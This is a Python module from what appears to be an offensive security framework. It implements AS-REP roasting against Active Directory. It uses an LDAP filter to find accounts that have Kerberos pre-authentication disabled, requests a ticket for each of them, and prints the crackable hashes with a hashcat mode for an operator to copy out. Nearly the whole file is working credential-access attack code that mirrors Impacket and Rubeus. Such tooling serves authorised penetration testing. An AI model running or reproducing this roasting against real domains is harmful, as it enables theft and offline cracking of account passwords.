"""kerberos.as-reproasting — find accounts with UF_DONT_REQUIRE_PREAUTH set
and AS-REP roast every one of them (DESIGN.md §5 credential-access).
Mirrors Impacket's GetNPUsers.py / Rubeus `asreproast`.

No credential is needed for the roasted account itself — that's the
attack — only for the initial LDAP sweep that finds which accounts have
the flag set. READ_ONLY: nothing in AD is modified, a vulnerable account
just hands back a crackable ticket.
"""
from __future__ import annotations

from froot.core.module import Finding, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.kerberos_client import KerberosRoastError, asrep_roast_hash
from froot.domains.ad.proto.ldap_client import LdapClient

UF_ACCOUNTDISABLE = 2
UF_DONT_REQUIRE_PREAUTH = 4194304

ASREP_ROASTABLE_FILTER = (
    f"(&(UserAccountControl:1.2.840.113556.1.4.803:={UF_DONT_REQUIRE_PREAUTH})"
    f"(!(UserAccountControl:1.2.840.113556.1.4.803:={UF_ACCOUNTDISABLE}))"
    f"(!(objectCategory=computer)))"
)


class AsRepRoastingModule(Module):
    id = "kerberos.as-reproasting"
    phase = Phase.CREDACCESS
    attack_ids = ("T1558.004",)
    summary = "AS-REP roast every account with UF_DONT_REQUIRE_PREAUTH set"
    mirrors = "Impacket GetNPUsers.py / Rubeus asreproast"
    requires = ("LDAP_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--user",), {"default": None, "help": "roast only this sAMAccountName (skips the LDAP sweep)"}),
    )

    def help_text(self) -> str:
        return super().help_text().replace(f"froot {self.phase.value} ", "froot kerberos ", 1)

    def _candidates(self, ctx: ModuleContext) -> list[str]:
        if ctx.params.get("user"):
            return [ctx.params["user"]]
        target = ctx.require_target()
        client = LdapClient(target, ctx.auth).connect()
        try:
            results = client.search(ASREP_ROASTABLE_FILTER, attributes=["sAMAccountName"])
        finally:
            client.close()
        return [str(r.attributes.get("sAMAccountName") or r.dn) for r in results]

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        usernames = self._candidates(ctx)

        findings = []
        if not usernames:
            findings.append(Finding(summary="no UF_DONT_REQUIRE_PREAUTH accounts found"))
            return ModuleResult(findings=findings)

        for username in usernames:
            try:
                tickethash = asrep_roast_hash(target, ctx.auth, username)
            except KerberosRoastError as exc:
                findings.append(Finding(summary=f"{username}: not roastable ({exc})"))
                continue
            findings.append(
                Finding(
                    # The hash itself goes in the summary (not just `data`)
                    # since echo_outcomes() only ever prints finding.summary
                    # — this is the one thing an operator needs to copy out.
                    summary=f"AS-REP hash for '{username}' (hashcat -m 18200): {tickethash}",
                    severity="high",
                    data={"username": username, "hash": tickethash},
                )
            )
        return ModuleResult(findings=findings)

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        usernames = self._candidates(ctx)
        return ModuleResult(
            findings=[Finding(summary=f"would attempt to AS-REP roast {len(usernames)} account(s): {', '.join(usernames) or '(none found)'}")]
        )


default_registry.register(AsRepRoastingModule())
